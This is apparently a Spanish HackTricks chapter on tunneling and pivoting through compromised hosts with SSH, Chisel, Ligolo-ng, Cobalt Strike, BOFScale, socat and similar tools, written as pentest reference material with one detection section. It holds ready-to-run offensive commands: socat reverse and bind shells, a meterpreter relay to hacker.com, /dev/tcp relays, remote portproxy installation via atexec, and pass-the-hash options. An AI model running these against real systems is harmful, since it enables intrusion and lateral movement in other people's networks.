# Tunelización y reenvío de puertos

{{#include ../banners/hacktricks-training.md}}

Para publicar un servicio HTTP o TCP local a través de un relay público, consulta [exposing local services to the internet](expose-local-to-the-internet.md). Este capítulo cubre el reenvío y el pivoting entre hosts.

## Consejo de Nmap

> [!WARNING]
> La compatibilidad de Nmap con proxy está limitada a conexiones TCP y no afecta a los análisis de ping, puertos ni detección de SO. Cuando el scanner está detrás de un proxy SOCKS, **desactiva el descubrimiento de hosts** (`-Pn`) y usa un **TCP connect scan** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Host -> Jump -> InternalA -> InternalB**

El comando final usa las opciones `-u` e `-i` de Evil-WinRM para identificar la cuenta y el host WinRM; el puerto WinRM predeterminado es 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH puede reenviar conexiones X11, puertos TCP arbitrarios y sockets de dominio Unix a través de su canal cifrado.<sup>[[6]](#references)</sup>

Conexión gráfica SSH (X)

`-Y` habilita el reenvío confiable de X11 y `-C` solicita la compresión de los datos reenviados.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### Remote Port2Port

Abrir un puerto nuevo en el servidor SSH --> Otro puerto

El reenvío remoto (`-R`) escucha en el servidor SSH y se conecta al lado local; la dirección de enlace explícita controla qué interfaces pueden acceder a ese listener.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Puerto local --> Host comprometido (SSH) --> Third_box:Port

El forwarding local (`-L`) escucha en el cliente y se conecta al destino desde el lado del servidor SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### Port2hostnet (proxychains)

Puerto local --> Host comprometido (SSH) --> Donde sea

El reenvío dinámico (`-D`) crea un listener SOCKS4/SOCKS5 local cuyas conexiones se abren desde el lado remoto.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### Varios saltos con ProxyJump

`-J`/`ProxyJump` se conecta al objetivo a través de uno o más hosts de salto separados por comas. Las opciones de reenvío siguen perteneciendo a la conexión SSH final, por lo que el listener SOCKS de abajo abre destinos desde `internal-target`, no desde el primer bastión. Así se evita iniciar sesión en un host de salto y ejecutar allí un segundo cliente SSH.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Las opciones específicas del host para las máquinas de salto deben colocarse en `~/.ssh/config`; la configuración de línea de comandos destinada al destino no se aplica automáticamente a los hosts intermedios.<sup>[[6]](#references)</sup>

### Reverse Port Forwarding

Esto es útil para obtener reverse shells desde hosts internos a través de una DMZ hasta tu host:

La configuración `GatewayPorts` del servidor controla si un forward remoto puede enlazarse más allá de la interfaz loopback; su valor predeterminado es `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### VPN-Tunnel

Este ejemplo basado en root crea dispositivos de túnel en ambos hosts. El servidor debe permitir el reenvío de tun y la cuenta seleccionada debe tener acceso al dispositivo tun; `PermitRootLogin yes` es una forma de usar la cuenta `root` aquí.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Habilitar el forwarding en el lado del servidor

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Configura una nueva ruta en el lado del cliente

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Seguridad – Ataque Terrapin (CVE-2023-48795)**  
> OpenSSH 9.6 añadió una extensión strict-KEX para contrarrestar el ataque de integridad de Terrapin en la fase inicial del transporte. Actualiza ambos extremos siempre que sea posible y sigue las indicaciones del proveedor para implementaciones antiguas, en lugar de asumir que un canal reenviado está protegido solo por la versión.<sup>[[8]](#references)</sup>

## SSHUTTLE

Puedes **tunnel** todo el **traffic** a una **subred** a través de un host mediante **ssh**.\
Por ejemplo, reenviar todo el tráfico dirigido a 10.10.10.0/24

`sshuttle` proporciona proxy transparente a través de SSH y permite seleccionar subredes y un comando SSH personalizado, como se muestra a continuación.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Conéctate con una clave privada

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

`portfwd` de Metasploit admite el reenvío local y remoto, mientras que su módulo de proxy SOCKS está diseñado para funcionar con rutas de sesión o `autoroute` y, en estos ejemplos, escucha en el puerto 1080 de forma predeterminada.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Puerto local --> Host comprometido (sesión activa) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Otra forma:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

El Beacon de Cobalt Strike puede retransmitir conexiones SOCKS4a/SOCKS5 a través de un Beacon; `rportfwd` abre un puerto en el host comprometido, mientras que `rportfwd_local` inicia la conexión con el destino desde el cliente de Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### SOCKS proxy

Abre un puerto en el Team Server en las interfaces que deban enrutar el tráfico a través del Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> En este caso, el **puerto se abre en el host de Beacon**, no en el Team Server, y el tráfico se envía al Team Server y, desde allí, al host:puerto indicado.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

El manual de reverse forwarding señala el siguiente comportamiento:<sup>[[14]](#references)</sup>

- El reverse port forward de Beacon está diseñado para **tunelizar tráfico hacia el Team Server, no para retransmitirlo entre máquinas individuales**.
- El tráfico se **tuneliza dentro del tráfico C2 de Beacon**, incluidos los enlaces P2P.
- Los puertos altos suelen evitar las restricciones de puertos privilegiados, pero siguen aplicándose las políticas del sistema operativo de destino y las restricciones de los listeners existentes.

### rPort2Port local

> [!WARNING]
> En este caso, el **puerto se abre en el host de Beacon**, no en el Team Server, y el **tráfico se envía al cliente de Cobalt Strike** (no al Team Server) y, desde allí, al host:puerto indicado.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## Overlay de espacio de usuario de Yggdrasil con yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) se conecta a la mesh IPv6 cifrada de Yggdrasil sin una interfaz TUN ni privilegios de administrador. Proporciona un listener SOCKS5 local para conexiones hacia el overlay y reenvío TCP en cualquiera de las dos direcciones.<sup>[[64]](#references)</sup> Un pivot debe poder alcanzar un peer configurado, y el endpoint del operador también debe conectarse a la mesh para alcanzar su dirección del overlay.<sup>[[65]](#references)</sup>

Genera una configuración y agrega un URI de peer accesible a su sección `Peers`; luego elige el listener SOCKS o el modo de exposición de puertos remotos.<sup>[[64]](#references)[[65]](#references)</sup> Este último expone un servicio enlazado a `127.0.0.1:8080` en el puerto `18080` de la dirección Yggdrasil del nodo, no en la Internet ordinaria. En una mesh pública, otros nodos del overlay podrían alcanzar el servicio expuesto, por lo que una conexión de peer no constituye un límite de control de acceso.<sup>[[64]](#references)[[66]](#references)</sup> Los comandos siguientes son ejecuciones alternativas del mismo nodo.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Un agente de Go puede integrar la pila en espacio de usuario en vez de iniciar un proceso `yggstack` independiente. ESET documentó una implementación que generaba una nueva identidad Ed25519 en cada inicio, cambiando su dirección IPv6 de overlay, y establecía `NodeInfo` vacío junto con `NodeInfoPrivacy` para limitar los metadatos del nodo divulgados. Se comunicaba con un endpoint HTTPS dentro de la mesh y podía exponer un listener TCP local mediante su dirección de overlay.<sup>[[64]](#references)[[67]](#references)</sup>

El overlay puede ocultar el destino final desde una vista de egreso ordinaria, pero no las conexiones entre peers ni la dirección IP de origen visible para los peers directos. Yggdrasil no proporciona anonimato.<sup>[[66]](#references)[[67]](#references)</sup> Consulta [privacidad de red y conectividad anónima](../privacy/network-privacy-and-anonymous-connectivity.md) para conocer la diferencia entre transporte cifrado y anonimato.

## Tailcat: reenvío TCP en espacio de usuario sin cuenta

Tailcat usa el plano de datos de WireGuard/NAT traversal/DERP de Tailscale sin el plano de control de Tailscale. No necesita una cuenta de Tailscale ni privilegios de administrador, y no instala rutas en el host ni cambia el DNS. A diferencia de [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) o del [tailnet BOFScale en proceso](#bofscale---cdn-fronted-in-process-tailnet), el servidor comparte una *dirección tailcat* por un canal externo. El cliente usa esa dirección para acceder a un puerto servido por el nodo remoto.<sup>[[62]](#references)</sup>

Para un servicio TCP que ya está escuchando en el puerto `4444` del nodo remoto, inicia `serve` allí y pasa la dirección que imprime a `forward` en el cliente. El segundo comando enlaza `127.0.0.1:18080` de forma predeterminada, de modo que un proceso local que solo admita sockets TCP normales puede conectarse a ese puerto loopback mientras Tailcat transporta su tráfico al puerto remoto `4444`.<sup>[[62]](#references)</sup> Los números de puerto no son especiales para Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

La dirección contiene la clave pública WireGuard del servidor y, de forma predeterminada en las versiones actuales, una clave precompartida. Trátala como una credencial: un servidor sin restricciones acepta a cualquier peer que conozca la dirección. Una dirección efímera deja de funcionar cuando se cierra el servidor. Una clave `default` guardada hace que `serve` reutilice una dirección estable en ejecuciones posteriores, así que revisa el mensaje de inicio y restringe los clientes con `serve --allow` si la dirección puede quedar expuesta.<sup>[[62]](#references)</sup>

Las conexiones pueden usar una ruta UDP directa o un relay DERP. Esto evita tener que usar un dominio C2 dedicado, pero no hace que la actividad de red desaparezca.<sup>[[62]](#references)[[63]](#references)</sup>

## BOFScale: tailnet en proceso con CDN

[BOFScale](https://github.com/NetSPI/BOFscale) ejecuta un overlay Tailscale modificado dentro de un implante C2 de Windows, sin instalar un driver TUN ni un servicio. Sus tres componentes son un BOF-PE `tailscaled` `c-shared` asíncrono en CGo, un pequeño BOF-PE en C++ que se comunica con la API local y un puente TCP-a-SOCKS5 asíncrono `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### TS2021 y DERP compatibles con CDN

Tailscale normalmente usa actualizaciones HTTP propietarias para el canal de control TS2021 basado en Noise y el relay DERP. BOFScale conserva esos flujos de bytes, pero los transporta en WebSockets RFC 6455, usando `Sec-WebSocket-Protocol: ts2021` o `derp`, de modo que un origen Headscale/DERP controlado por el operador puede ubicarse detrás de una CDN que solo acepta actualizaciones WebSocket estándar. El cliente modificado vuelve a intentar TS2021 por WebSockets tras un HTTP `500`, vuelve a intentar DERP tras un HTTP `426` y hace que el dialer WebSocket de DERP respete la configuración del proxy del host; el BOF establece `TS_DEBUG_DERP_WS_CLIENT=1` para omitir el primer intento, que se sabe que falla.<sup>[[53]](#references)[[54]](#references)</sup>

La CDN y el proxy de origen deben preservar las actualizaciones WebSocket para `/ts2021` y `/derp`, reenviar `/key` como HTTP normal y desactivar los timeouts internos de lectura/escritura, ya que las sesiones de relay pueden permanecer abiertas indefinidamente. La configuración de Headscale proporcionada habilita `verify_clients`, publica solo el mapa DERP integrado del operador y deja `derp.urls` vacío para impedir el fallback a los relays operados por Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### Daemon en proceso y control por named pipe

A menos que se sobrescriba, el punto de entrada del BOF inicia `tailscaled` con `-tun=userspace-networking`, `-state mem:` y `-no-logs-no-support`, y luego crea un pipe con nombre UUID. Redirige stdout/stderr de Go mediante un pipe del sistema operativo a la API de salida de Beacon, de modo que el daemon completo y el runtime de Go permanecen en memoria, pero el estado y los logs no se escriben en un directorio de Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

El cliente ligero reproduce la API local HTTP/1.0 de Tailscale a través de ese pipe. Abre el pipe con `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` porque la capa `safesocket` del daemon suplanta al cliente del pipe, envía `Tailscale-Cap: 125` y mapea la API local a operaciones de activación, desactivación, estado, anuncio de rutas y apagado.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> No descargues un BOF-PE de Go mapeado manualmente después de pedirle al daemon que se apague: las goroutines del runtime y del recolector de basura pueden seguir ejecutándose desde memoria que el loader desmapea. Ejecuta `tailscaled` en un proceso sacrificable y termina ese proceso para la limpieza final.<sup>[[54]](#references)</sup>

### Enrutar el tráfico originado en el host a través de SOCKS5 en espacio de usuario

Las conexiones entrantes del tailnet y las rutas de subred anunciadas funcionan dentro de la pila de red en espacio de usuario, pero los procesos normales del host comprometido no tienen una ruta del sistema operativo hacia el overlay. Por eso, `socksportfwd` escucha en un puerto TCP accesible desde la víctima, negocia SOCKS5 `NO AUTH` con el listener `0.0.0.0:1080` del daemon, envía `CONNECT` a un destino del tailnet y retransmite ambos sentidos de forma asíncrona. Si el destino es un nombre MagicDNS, usa `ATYP_DOMAIN`, lo que permite que `tailscaled` resuelva el nombre sin exponerlo al resolver de Windows.<sup>[[53]](#references)[[54]](#references)</sup>

A continuación se muestra un flujo mínimo para el operador; tanto el nodo del operador como el implante deben usar los binarios modificados, ya que Tailscale estándar no puede atravesar este diseño con CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

El reenvío local puede separar el listener de autenticación aparente de la herramienta de relay: fuerza a una máquina a autenticarse en el puerto enlazado del host comprometido, reenvía la conexión a través de la tailnet hasta `ntlmrelayx` y la retransmite a AD CS, LDAP, HTTP, SMB u otro destino compatible. Consulta [WebDAV NTLM coercion](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) y [ESC8 relay to AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) para las etapas específicas de cada vulnerabilidad; BOFScale solo proporciona el transporte.<sup>[[54]](#references)</sup>

### Detección

Busca la combinación, no un único indicador débil: un runtime de Go en un proceso que normalmente no está basado en Go, un pipe UUID con SDDL permisivo `D:(A;;GA;;;WD)`, un listener SOCKS inesperado en `0.0.0.0:1080` y conexiones WebSocket TLS de larga duración a direcciones CDN. Con inspección TLS, marca `Sec-WebSocket-Protocol: derp` o `ts2021` cuando el proceso propietario no sea un servicio `tailscaled` autorizado. Las reglas `bofscale.yar` del repositorio proporcionan firmas de memoria para los tres componentes de BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

El proyecto proporciona endpoints de túnel web como `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` y `tunnel.php`; carga uno de los endpoints compatibles antes de iniciar el proxy local.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Puedes descargarlo desde la página de releases de [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel transporta tráfico TCP/UDP a través de HTTP mediante una conexión protegida por SSH; usa compilaciones compatibles de cliente/servidor y verifica la sintaxis de comandos de la versión seleccionada.<sup>[[16]](#references)</sup>

### socks

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### Port forwarding

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) transporta forwards estáticos o dinámicos mediante WebSocket, HTTP/2 o WebTransport (HTTP/3 sobre QUIC). Las compilaciones actuales admiten TCP, UDP, sockets Unix, stdio, SOCKS5, proxy HTTP y listeners de proxy transparente en Linux, tanto en modo forward como reverse.<sup>[[52]](#references)</sup>

### Reverse SOCKS5 pivot

Ejecuta el servidor en el atacante y haz que el pivot se conecte hacia fuera con `-R`. En esta dirección, el listener SOCKS5 se crea en el **servidor**, mientras que las conexiones solicitadas se originan en la red del **cliente/pivot**.<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Un reverse static forward utiliza la misma dirección. Por ejemplo, lo siguiente expone `10.10.10.20:445`, tal como se alcanza desde el pivot, en el puerto `8445` de loopback del atacante:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### Salida y detalles de transporte

- Añade `-p http://user:pass@proxy:8080` al cliente para atravesar un proxy HTTP explícito. Usa `socks5h://127.0.0.1:1080` en clientes como `curl` (o habilita el DNS a través del proxy en la aplicación) para que los nombres internos se resuelvan más allá del túnel, en lugar de filtrarse al resolver local.<sup>[[52]](#references)</sup>
- `wss://` selecciona WebSocket protegido con TLS. Un cliente `https://` selecciona HTTP/2, pero el almacenamiento en búfer o la conversión a HTTP/1 por parte de proxies inversos/CDN suele interrumpir el flujo bidireccional; expón directamente el servidor wstunnel al probar este modo.<sup>[[52]](#references)</sup>
- `wts://` selecciona WebTransport sobre QUIC. Inicia el servidor con `--enable-webtransport` (o una URL de escucha `wts://`) y permite UDP en el puerto de escucha. Este modo no puede atravesar un proxy `HTTP CONNECT` convencional porque ese proxy transporta TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> El proyecto upstream advierte que no se debe considerar su certificado autofirmado integrado como protección de la privacidad. Es preferible usar un certificado personalizado válido junto con `--tls-verify-certificate` (o mTLS), mantener los listeners del proxy en loopback salvo que se pretenda el acceso remoto y tunelizar protocolos que ya sean seguros cuando la confidencialidad sea importante.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

La guía de inicio rápido de Ligolo-ng documenta una interfaz TUN en el proxy, la validación de la huella digital del certificado del agente y la configuración de rutas para la red tunelizada.<sup>[[17]](#references)</sup>

### Tunelización

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### Vinculación y escucha del agente

Ligolo-ng puede agregar listeners en el agente que reenvían a una dirección del lado del proxy, y su rango reservado `240.0.0.0/4` se puede enrutar para acceder a servicios locales del agente.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### Puertos locales del agente de Access

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot inicia el túnel inverso desde la víctima y expone un proxy SOCKS4 en la dirección loopback del atacante; su README también documenta las credenciales de proxy NTLM y las opciones de hash.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivot a través de **NTLM proxy**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat combina tipos de dirección como `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` y `PROXY`; los ejemplos siguientes combinan esos puntos de conexión documentados.<sup>[[21]](#references)</sup>

### Bind shell

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### Reverse shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### Port2Port a través de socks

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### Meterpreter a través de Socat SSL

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Puedes atravesar un **proxy no autenticado** con el tipo de dirección `PROXY` documentado de socat ejecutando esta línea en lugar de la última en la consola de la víctima.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### Túnel SSL de Socat

**Consola /bin/sh**

Crea certificados en ambos lados: cliente y servidor

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### Remote Port2Port

Conecta el puerto SSH local (22) al puerto 443 del host atacante

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink es la herramienta de conexión de línea de comandos de PuTTY, con opciones de reenvío SSH similares a las de `ssh`.<sup>[[22]](#references)</sup>

Usa `-P` en mayúscula para el puerto SSH. Se conserva `-pw` por compatibilidad, pero expone la contraseña en la lista de procesos; cuando sea posible, prefiere la autenticación con claves o `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Como este binario se ejecutará en la víctima y es un cliente SSH, abre el servicio SSH y el puerto para la conexión inversa; el siguiente comando usa `-R` para reenviar un puerto accesible localmente a la máquina del atacante.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Usa un contexto con los permisos que requiere el host al crear o modificar reglas `portproxy` persistentes. Microsoft documenta las formas `v4tov4` de agregar, mostrar y eliminar que se usan a continuación.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### Implementación de `portproxy` mediante una tarea programada

Cuando se dispone de credenciales administrativas, la ejecución remota de Task Scheduler puede instalar una regla nativa de reenvío sin cargar un relay dedicado. Por ejemplo, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) puede hacer que un pivot escuche en TCP/443 y retransmita la conexión a un servicio SMB interno.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

La regla es persistente, así que enumérala con `netsh interface portproxy show v4tov4` y elimínala explícitamente después de probarla. Recuerda que `portproxy` solo proporciona reenvío; el firewall del host también debe permitir el puerto de escucha.<sup>[[24]](#references)</sup>

## SocksOverRDP & Proxifier

Necesitas tener **acceso RDP al sistema**.\
Descarga:

SocksOverRDP utiliza canales virtuales dinámicos de Remote Desktop para transportar una conexión SOCKS5 a través de una sesión RDP existente; el plugin del cliente escucha en `127.0.0.1:1080`, mientras que el componente del servidor se ejecuta en el destino RDP.<sup>[[25]](#references)</sup>

